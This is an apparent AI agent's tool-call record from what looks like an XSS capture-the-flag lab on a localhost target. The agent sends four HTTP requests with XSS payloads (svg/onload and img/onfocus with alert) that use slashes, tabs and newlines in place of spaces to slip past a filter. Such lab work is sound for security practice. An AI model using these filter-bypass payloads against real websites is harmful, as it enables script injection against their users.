# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 探测/替代空格及onload/onfocus是否被过滤

## Params

```json
{"@action":"tool_compose","human_readable_thought":"探测/替代空格及onload/onfocus是否被过滤","identifier":"probe_no_space_bypass","next_movements":[{"id":"probe_alert_keyword","op":"done"},{"id":"probe_onmouseover_backtick","op":"done"},{"id":"probe_onfocus_backtick","op":"delete"},{"id":"probe_onload_backtick","op":"delete"},{"content":"确认/、%09、%0A能否替代空格通过过滤","id":"probe_slash_space_bypass","op":"add"},{"id":"probe_event_handler_boundary","op":"doing"}],"tool_compose_payload":"[{\"call_id\":\"probe_slash_replacement\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试\u003csvg/onload=alert`XSS`\u003e用/替代空格是否绕过space过滤，同时确认onload是否在黑名单\",\"params\":{\"url\":\"http://127.0.0.1:32786/page\",\"query-params\":\"name=\u003csvg/onload=alert`XSS`\u003e\",\"method\":\"GET\",\"timeout\":10,\"redirect-times\":0}},{\"call_id\":\"probe_onfocus_no_space\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试\u003cimg/src=x/onfocus=alert`XSS`autofocus\u003e用/替代空格，确认onfocus是否被过滤\",\"params\":{\"url\":\"http://127.0.0.1:32786/page\",\"query-params\":\"name=\u003cimg/src=x/onfocus=alert`XSS`autofocus\u003e\",\"method\":\"GET\",\"timeout\":10,\"redirect-times\":0}},{\"call_id\":\"probe_dollar_tab_space\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试$%09或%09(tab)替代空格：\u003csvg\\t/onload=alert`XSS`\u003e，确认tab是否被过滤\",\"params\":{\"url\":\"http://127.0.0.1:32786/page\",\"query-params\":\"name=\u003csvg\\t/onload=alert`XSS`\u003e\",\"method\":\"GET\",\"timeout\":10,\"redirect-times\":0}},{\"call_id\":\"probe_newline_space\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试换行符%0A替代空格：\u003csvg\\nonload=alert`XSS`\u003e，确认换行是否被过滤\",\"params\":{\"url\":\"http://127.0.0.1:32786/page\",\"query-params\":\"name=\u003csvg\\nonload=alert`XSS`\u003e\",\"method\":\"GET\",\"timeout\":10,\"redirect-times\":0}}]"}
```

